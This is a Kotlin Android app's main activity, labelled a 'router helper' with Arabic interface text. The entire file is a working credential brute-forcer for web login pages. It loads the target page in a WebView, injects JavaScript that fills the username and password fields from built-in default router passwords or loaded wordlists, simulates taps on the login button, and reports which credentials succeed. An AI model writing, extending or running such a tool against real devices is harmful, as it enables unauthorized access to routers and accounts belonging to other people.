package com.example.routerhelper

import android.annotation.SuppressLint
import android.app.AlertDialog
import android.graphics.Color
import android.net.Uri
import android.os.Bundle
import android.os.Handler
import android.os.Looper
import android.os.SystemClock
import android.view.MotionEvent
import android.view.View
import android.webkit.WebChromeClient
import android.webkit.WebView
import android.webkit.WebViewClient
import android.widget.*
import androidx.activity.result.contract.ActivityResultContracts
import androidx.appcompat.app.AppCompatActivity
import org.json.JSONObject
import java.io.BufferedReader
import java.io.InputStreamReader

class MainActivity : AppCompatActivity() {

    private lateinit var webView: WebView
    private lateinit var etUrl: EditText
    private lateinit var btnGo: Button
    private lateinit var tvStatus: TextView
    private lateinit var btnTargetLogin: TextView
    private lateinit var rgMode: RadioGroup
    private lateinit var rbSingleField: RadioButton
    private lateinit var rbDualField: RadioButton
    private lateinit var etFixedUser: EditText
    private lateinit var btnLoadFiles: Button
    private lateinit var btnStartStop: Button

    private var userList = mutableListOf("admin")
    private var passList = mutableListOf("admin", "1234", "12345678", "password", "admin123")

    private var isRunning = false
    private val handler = Handler(Looper.getMainLooper())
    private var combinations = mutableListOf<Pair<String, String>>()
    private var currentIndex = 0
    private var initialUrl = ""

    private var pickingUsersFile = false
    private val filePickerLauncher = registerForActivityResult(ActivityResultContracts.GetContent()) { uri: Uri? ->
        uri?.let {
            val lines = readLinesFromUri(it)
            if (lines.isNotEmpty()) {
                if (pickingUsersFile) {
                    userList = lines.toMutableList()
                    Toast.makeText(this, "تم تحميل ${userList.size} اسم مستخدم", Toast.LENGTH_SHORT).show()
                } else {
                    passList = lines.toMutableList()
                    Toast.makeText(this, "تم تحميل ${passList.size} كلمة مرور", Toast.LENGTH_SHORT).show()
                }
            } else {
                Toast.makeText(this, "الملف فارغ!", Toast.LENGTH_SHORT).show()
            }
        }
    }

    @SuppressLint("SetJavaScriptEnabled", "ClickableViewAccessibility")
    override fun onCreate(savedInstanceState: Bundle?) {
        super.onCreate(savedInstanceState)
        setContentView(R.layout.activity_main)

        initViews()
        setupWebView()
        setupDraggableTarget()
        setupListeners()
    }

    private fun initViews() {
        webView = findViewById(R.id.webView)
        etUrl = findViewById(R.id.etUrl)
        btnGo = findViewById(R.id.btnGo)
        tvStatus = findViewById(R.id.tvStatus)
        btnTargetLogin = findViewById(R.id.btnTargetLogin)
        rgMode = findViewById(R.id.rgMode)
        rbSingleField = findViewById(R.id.rbSingleField)
        rbDualField = findViewById(R.id.rbDualField)
        etFixedUser = findViewById(R.id.etFixedUser)
        btnLoadFiles = findViewById(R.id.btnLoadFiles)
        btnStartStop = findViewById(R.id.btnStartStop)
    }

    @SuppressLint("SetJavaScriptEnabled")
    private fun setupWebView() {
        webView.settings.apply {
            javaScriptEnabled = true
            domStorageEnabled = true
            builtInZoomControls = true
            displayZoomControls = false
            useWideViewPort = true
            loadWithOverviewMode = true
        }
        webView.webChromeClient = WebChromeClient()
        webView.webViewClient = object : WebViewClient() {
            override fun onPageFinished(view: WebView?, url: String?) {
                super.onPageFinished(view, url)
                url?.let { etUrl.setText(it) }
            }
        }
        webView.loadUrl(etUrl.text.toString())
    }

    @SuppressLint("ClickableViewAccessibility")
    private fun setupDraggableTarget() {
        var dX = 0f
        var dY = 0f
        btnTargetLogin.setOnTouchListener { view, event ->
            val parent = view.parent as View
            when (event.action) {
                MotionEvent.ACTION_DOWN -> {
                    dX = view.x - event.rawX
                    dY = view.y - event.rawY
                }
                MotionEvent.ACTION_MOVE -> {
                    var newX = event.rawX + dX
                    var newY = event.rawY + dY
                    newX = newX.coerceIn(0f, (parent.width - view.width).toFloat().coerceAtLeast(0f))
                    newY = newY.coerceIn(0f, (parent.height - view.height).toFloat().coerceAtLeast(0f))
                    view.x = newX
                    view.y = newY
                }
            }
            true
        }
    }

    private fun setupListeners() {
        btnGo.setOnClickListener {
            var url = etUrl.text.toString().trim()
            if (!url.startsWith("http://") && !url.startsWith("https://")) {
                url = "http://$url"
            }
            webView.loadUrl(url)
        }

        rgMode.setOnCheckedChangeListener { _, checkedId ->
            etFixedUser.visibility = if (checkedId == R.id.rbSingleField) View.VISIBLE else View.GONE
        }

        btnLoadFiles.setOnClickListener {
            val options = arrayOf("تحميل ملف كلمات المرور (Passwords)", "تحميل ملف أسماء المستخدمين (Users)")
            AlertDialog.Builder(this)
                .setTitle("إدارة القوائم")
                .setItems(options) { _, which ->
                    pickingUsersFile = (which == 1)
                    filePickerLauncher.launch("text/*")
                }
                .show()
        }

        btnStartStop.setOnClickListener {
            if (isRunning) {
                stopTesting("تم إيقاف الاختبار يدوياً.")
            } else {
                startTesting()
            }
        }
    }

    private fun startTesting() {
        combinations.clear()
        if (rbSingleField.isChecked) {
            val fixedUser = etFixedUser.text.toString().trim()
            for (pass in passList) {
                combinations.add(Pair(fixedUser, pass))
            }
        } else {
            for (user in userList) {
                for (pass in passList) {
                    combinations.add(Pair(user, pass))
                }
            }
        }

        if (combinations.isEmpty()) {
            Toast.makeText(this, "القائمة فارغة!", Toast.LENGTH_SHORT).show()
            return
        }

        isRunning = true
        currentIndex = 0
        initialUrl = webView.url ?: ""

        btnStartStop.text = "إيقاف الاختبار"
        btnStartStop.setBackgroundColor(Color.parseColor("#C62828"))

        runNextAttempt()
    }

    private fun stopTesting(reason: String) {
        isRunning = false
        handler.removeCallbacksAndMessages(null)
        btnStartStop.text = "بدء الاختبار"
        btnStartStop.setBackgroundColor(Color.parseColor("#2E7D32"))
        tvStatus.text = reason
    }

    private fun runNextAttempt() {
        if (!isRunning) return

        if (currentIndex >= combinations.size) {
            stopTesting("انتهى الفحص بالكامل دون العثور على تطابق.")
            return
        }

        val (user, pass) = combinations[currentIndex]
        val attemptNum = currentIndex + 1
        tvStatus.text = "محاولة ($attemptNum / ${combinations.size}) -> User: $user | Pass: $pass"

        val safeUserJson = JSONObject.quote(user)
        val safePassJson = JSONObject.quote(pass)

        val jsFillScript = """
            (function() {
                var uVal = $safeUserJson;
                var pVal = $safePassJson;
                function setNativeValue(element, value) {
                    if (!element) return;
                    element.focus();
                    element.value = value;
                    element.dispatchEvent(new Event('input', { bubbles: true }));
                    element.dispatchEvent(new Event('change', { bubbles: true }));
                    element.dispatchEvent(new KeyboardEvent('keyup', { bubbles: true }));
                }
                function findAndFill(doc) {
                    var passField = doc.querySelector('input[type="password"]');
                    if (!passField) return false;
                    var textFields = doc.querySelectorAll('input[type="text"], input[type="email"], input:not([type])');
                    var userField = null;
                    for (var i = 0; i < textFields.length; i++) {
                        if (textFields[i].offsetParent !== null) {
                            userField = textFields[i];
                            break;
                        }
                    }
                    if (userField && uVal !== '') {
                        setNativeValue(userField, uVal);
                    }
                    setNativeValue(passField, pVal);
                    return true;
                }
                if (findAndFill(document)) return true;
                var frames = document.querySelectorAll('iframe, frame');
                for (var f = 0; f < frames.length; f++) {
                    try {
                        var fDoc = frames[f].contentDocument || frames[f].contentWindow.document;
                        if (findAndFill(fDoc)) return true;
                    } catch(e) {}
                }
                return false;
            })();
        """.trimIndent()

        webView.evaluateJavascript(jsFillScript) { result ->
            if (!isRunning) return@evaluateJavascript

            if (result == "false" && currentIndex > 0) {
                val prev = combinations[currentIndex - 1]
                onSuccessFound(prev.first, prev.second)
                return@evaluateJavascript
            }

            handler.postDelayed({
                if (!isRunning) return@postDelayed
                simulateTouchOnTarget()

                handler.postDelayed({
                    if (!isRunning) return@postDelayed
                    verifyLoginResult(user, pass)
                }, 1800)

            }, 300)
        }
    }

    private fun simulateTouchOnTarget() {
        val targetCenterX = btnTargetLogin.x + (btnTargetLogin.width / 2f)
        val targetCenterY = btnTargetLogin.y + (btnTargetLogin.height / 2f)

        val downTime = SystemClock.uptimeMillis()
        val eventTime = SystemClock.uptimeMillis() + 50

        val downEvent = MotionEvent.obtain(
            downTime, eventTime, MotionEvent.ACTION_DOWN, targetCenterX, targetCenterY, 0
        )
        val upEvent = MotionEvent.obtain(
            downTime, eventTime + 50, MotionEvent.ACTION_UP, targetCenterX, targetCenterY, 0
        )

        webView.dispatchTouchEvent(downEvent)
        webView.dispatchTouchEvent(upEvent)

        downEvent.recycle()
        upEvent.recycle()
    }

    private fun verifyLoginResult(testedUser: String, testedPass: String) {
        val currentUrl = webView.url ?: ""
        if (currentUrl != initialUrl && !currentUrl.contains("login", ignoreCase = true)) {
            onSuccessFound(testedUser, testedPass)
            return
        }

        val checkJs = """
            (function() {
                if (document.querySelector('input[type="password"]')) return true;
                var frames = document.querySelectorAll('iframe, frame');
                for (var f = 0; f < frames.length; f++) {
                    try {
                        var fDoc = frames[f].contentDocument || frames[f].contentWindow.document;
                        if (fDoc.querySelector('input[type="password"]')) return true;
                    } catch(e) {}
                }
                return false;
            })();
        """.trimIndent()

        webView.evaluateJavascript(checkJs) { hasPasswordField ->
            if (!isRunning) return@evaluateJavascript

            if (hasPasswordField == "false") {
                onSuccessFound(testedUser, testedPass)
            } else {
                currentIndex++
                runNextAttempt()
            }
        }
    }

    private fun onSuccessFound(user: String, pass: String) {
        stopTesting("تم الدخول بنجاح! User: $user | Pass: $pass")
        AlertDialog.Builder(this)
            .setTitle("تم العثور على البيانات الصحيحة")
            .setMessage("اسم المستخدم: $user\nكلمة المرور: $pass")
            .setPositiveButton("حسناً", null)
            .show()
    }

    private fun readLinesFromUri(uri: Uri): List<String> {
        val list = mutableListOf<String>()
        try {
            contentResolver.openInputStream(uri)?.use { inputStream ->
                BufferedReader(InputStreamReader(inputStream)).use { reader ->
                    var line: String?
                    while (reader.readLine().also { line = it } != null) {
                        val trimmed = line!!.trim()
                        if (trimmed.isNotEmpty()) list.add(trimmed)
                    }
                }
            }
        } catch (e: Exception) {
            e.printStackTrace()
        }
        return list
    }
}